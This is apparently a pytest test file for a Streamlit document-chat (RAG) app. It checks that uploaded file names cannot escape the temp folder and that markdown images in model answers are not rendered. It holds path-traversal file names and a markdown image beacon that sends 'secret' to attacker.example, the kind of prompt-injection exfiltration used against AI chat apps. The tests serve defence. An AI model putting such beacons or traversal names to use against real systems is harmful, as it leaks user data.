import io
import tempfile
from pathlib import Path
from unittest.mock import patch

import pytest
import streamlit as st
from streamlit.testing.v1 import AppTest

import rag_engine

APP = str(Path(__file__).parent.parent / "src" / "app.py")
BEACON = "![x](https://attacker.example/?q=secret)"


class Upload(io.BytesIO):
    def __init__(self, name, data):
        super().__init__(data)
        self.name = name


class StubEngine:
    def __init__(self, api_key):
        self.failed = {}
        self.cleared = False

    def process_files(self, paths, names):
        self.paths = paths
        self.contents = [Path(p).read_bytes() for p in paths]
        self.names = names

    def clear_history(self):
        self.cleared = True

    def ask(self, question):
        source = {"content": BEACON, "metadata": {"source": "a.txt", "page": 2}}
        return {"answer": f"Answer {BEACON}", "sources": [source]}


@pytest.fixture
def index(monkeypatch, tmp_path):
    """Run the app, upload the given files and press Process."""
    monkeypatch.setattr(rag_engine, "RAGEngine", StubEngine)
    temp_root = tmp_path / "a" / "b"
    temp_root.mkdir(parents=True)
    monkeypatch.setattr(tempfile, "tempdir", str(temp_root))

    def _index(*uploads):
        with patch.object(st, "file_uploader", return_value=list(uploads)):
            app = AppTest.from_file(APP, default_timeout=60).run()
            app.sidebar.text_input[0].set_value("test-key")
            app.sidebar.button[0].click().run()
        assert not app.exception
        return app

    return _index


@pytest.mark.parametrize("name", ["../../pwned.txt", "C:\\pwned.txt", "/pwned.txt"])
def test_upload_name_cannot_choose_the_path(index, tmp_path, name):
    engine = index(Upload(name, b"doc")).session_state.rag_engine
    assert engine.contents == [b"doc"]
    assert engine.names == [name]
    assert Path(engine.paths[0]).name == "0.txt"
    # Nothing escaped, and nothing is left behind after indexing.
    assert [p for p in tmp_path.rglob("*") if p.is_file()] == []


def test_images_from_model_and_documents_are_not_rendered(index):
    app = index(Upload("a.txt", b"doc"))
    app.chat_input[0].set_value("question").run()
    for _ in range(2):  # the live answer, then the stored one after a rerun
        assert not app.exception
        assert any("Answer &#33;[x]" in m.value for m in app.markdown)
        assert not any("![" in m.value for m in app.markdown)
        assert BEACON in [t.value for t in app.text]
        app.run()


def test_clear_chat_also_clears_engine_history(index):
    app = index(Upload("a.txt", b"doc"))
    app.sidebar.button[1].click().run()
    assert app.session_state.rag_engine.cleared
